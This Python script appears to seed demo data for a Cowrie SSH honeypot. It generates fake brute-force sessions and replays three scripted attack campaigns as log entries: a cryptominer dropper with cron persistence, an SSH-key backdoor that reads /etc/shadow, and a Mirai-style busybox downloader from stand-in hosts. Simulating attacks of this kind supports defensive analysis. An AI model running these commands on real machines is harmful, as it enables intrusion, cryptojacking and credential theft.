import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUT_FILE = Path("data/raw/cowrie.json")

ASN_POOL = [
    ("159.65.210.44", 14061, "DigitalOcean, LLC", "US", "SSH-2.0-libssh2_1.10.0", "ec7378c1a82f5a8fc7c8b7a3"),
    ("45.148.10.92", 49505, "Selectel Network", "RU", "SSH-2.0-Go", "92f1e2c5a18b9a0e12d3f4a1"),
    ("103.145.12.88", 132203, "Tencent Building", "CN", "SSH-2.0-OpenSSH_7.4", "4a22b1e98f0c11d4a7c8e901"),
    ("185.220.101.7", 205100, "F3 Netze e.V.", "DE", "SSH-2.0-PUTTY", "b7812c99e0a123f4d5e6a7b8"),
    ("118.70.12.190", 7552, "Viettel Group", "VN", "SSH-2.0-libssh-0.8.7", "ec7378c1a82f5a8fc7c8b7a3"),
]

CAMPAIGNS = [
    # Campaign 1: XMRig Cryptominer deployment
    [
        "uname -a; lscpu; free -m",
        "ps aux | grep -E 'xmrig|kdevtmpfsi'; pkill -9 xmrig; killall -9 minerd",
        "wget http://198.51.100.42:8080/kdevtmpfsi -O /tmp/kdevtmpfsi; chmod +x /tmp/kdevtmpfsi",
        "/tmp/kdevtmpfsi --donate-level 1 -o stratum+tcp://pool.supportxmr.com:3333 -u 44AFFq5kSiGBoZ -k",
        "crontab -l; echo '*/15 * * * * /tmp/kdevtmpfsi' | crontab -; history -c",
    ],
    # Campaign 2: SSH Key Persistence + Recon
    [
        "id; whoami; w",
        "mkdir -p ~/.ssh && echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC9x8Z2 root@bot' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys",
        "cat /etc/passwd; cat /etc/shadow; ip a",
        "passwd root; unset HISTFILE; history -c",
    ],
    # Campaign 3: Mirai-style IoT/Linux Multi-Arch Dropper
    [
        "cd /tmp || cd /var/run || cd /mnt; busybox wget http://203.0.113.19/bins/sora.x86 -O /tmp/sora; chmod 777 /tmp/sora; /tmp/sora",
        "rm -rf /tmp/sora ~/.bash_history; history -c",
    ],
]

CREDENTIALS = [
    ("root", "123456"), ("root", "admin"), ("admin", "admin"),
    ("ubuntu", "ubuntu"), ("postgres", "postgres"), ("root", "P@ssw0rd2026!Corp"),
]

def generate_demo_logs(num_sessions: int = 85) -> None:
    OUT_FILE.parent.mkdir(parents=True, exist_ok=True)
    now = datetime.now(timezone.utc)
    events = []

    for i in range(num_sessions):
        sid = f"demo{i:04x}a9f1"
        ip, asn, org, cc, client_ver, hassh = random.choice(ASN_POOL)
        t0 = now - timedelta(hours=random.randint(1, 160), minutes=random.randint(0, 59))

        events.append({
            "eventid": "cowrie.session.connect",
            "session": sid,
            "timestamp": t0.isoformat(),
            "src_ip": ip, "src_port": random.randint(32000, 65000), "dst_port": 2222,
            "protocol": "ssh", "asn": asn, "as_org": org, "country_code": cc,
        })
        events.append({
            "eventid": "cowrie.client.version", "session": sid,
            "timestamp": (t0 + timedelta(seconds=1)).isoformat(), "version": client_ver,
        })
        events.append({
            "eventid": "cowrie.client.kex", "session": sid,
            "timestamp": (t0 + timedelta(seconds=1.5)).isoformat(), "hassh": hassh,
        })

        # Simulate failed brute-force attempts
        t_cur = t0 + timedelta(seconds=2)
        for _ in range(random.randint(1, 5)):
            u, p = random.choice(CREDENTIALS)
            events.append({
                "eventid": "cowrie.login.failed", "session": sid,
                "timestamp": t_cur.isoformat(), "username": u, "password": p,
            })
            t_cur += timedelta(seconds=1.5)

        # 65% of sessions succeed and execute a campaign
        if random.random() < 0.65:
            u, p = random.choice(CREDENTIALS[:4])
            events.append({
                "eventid": "cowrie.login.success", "session": sid,
                "timestamp": t_cur.isoformat(), "username": u, "password": p,
            })
            campaign = random.choice(CAMPAIGNS)
            for cmd in campaign:
                t_cur += timedelta(seconds=random.uniform(1.0, 4.0))
                events.append({
                    "eventid": "cowrie.command.input", "session": sid,
                    "timestamp": t_cur.isoformat(), "input": cmd,
                })
                if "wget http" in cmd:
                    url = [tok for tok in cmd.split() if tok.startswith("http")][0]
                    events.append({
                        "eventid": "cowrie.session.file_download", "session": sid,
                        "timestamp": (t_cur + timedelta(seconds=0.5)).isoformat(),
                        "url": url,
                        "shasum": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855" if "sora" in url else "8f434346648f6b96df89dda901c5176b10a6d83961dd3c1ac88b59b2dc327aa4",
                        "size": random.choice([48290, 1420980]),
                    })

        duration = round((t_cur - t0).total_seconds() + 1.0, 2)
        events.append({
            "eventid": "cowrie.session.closed", "session": sid,
            "timestamp": (t_cur + timedelta(seconds=1)).isoformat(), "duration": duration,
        })

    with OUT_FILE.open("w", encoding="utf-8") as f:
        for ev in sorted(events, key=lambda x: x["timestamp"]):
            f.write(json.dumps(ev) + "\n")
    print(f"[+] Seeded {len(events)} Cowrie events across {num_sessions} sessions in {OUT_FILE}")

if __name__ == "__main__":
    generate_demo_logs()
